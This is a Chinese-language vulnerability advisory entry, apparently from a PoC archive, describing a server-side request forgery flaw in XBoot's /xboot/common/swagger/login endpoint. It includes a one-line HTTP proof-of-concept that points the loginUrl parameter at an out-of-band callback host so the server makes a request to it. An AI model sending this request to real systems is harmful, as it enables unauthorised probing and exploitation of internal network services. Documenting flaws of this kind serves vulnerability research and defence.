---
title: Xboot /xboot/common/swagger/login 服务器端请求伪造漏洞
cve: ''
severity: 高危
type: 服务器端请求伪造
vendor: ''
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/pGbmfqw9RXmIGYEsvnuMqeb6FXxyz8O9Gd8mvV1J9kpAz6YT6fNOJNa9rtRhHB-n1OYYTrt4VVrKExdOJVxctqS7WEAYIgYS4b_fgNjc1JSnVhrW7LOEXg
references:
- https://gobysec.net/updates#
---

# Xboot /xboot/common/swagger/login 服务器端请求伪造漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pGbmfqw9RXmIGYEsvnuMqeb6FXxyz8O9Gd8mvV1J9kpAz6YT6fNOJNa9rtRhHB-n1OYYTrt4VVrKExdOJVxctqS7WEAYIgYS4b_fgNjc1JSnVhrW7LOEXg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：服务器端请求伪造
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

XBoot是基于Spring Boot 2.x的一站式前后端分离快速开发平台。XBoot /xboot/common/swagger/login 接口存在服务器端请求伪造漏洞，攻击者可构造恶意请求使服务器向任意地址发起HTTP请求并回显响应，探测和利用目标内网服务。

## PoC

```http
GET /xboot/common/swagger/login?loginUrl=https://.oast.online&username=x&password=x HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_xboot-xboot-common-swagger-login-服务器端请求伪造漏洞.http`](../../pocs/2026/2026_xboot-xboot-common-swagger-login-服务器端请求伪造漏洞.http)


## 参考链接

- https://gobysec.net/updates#
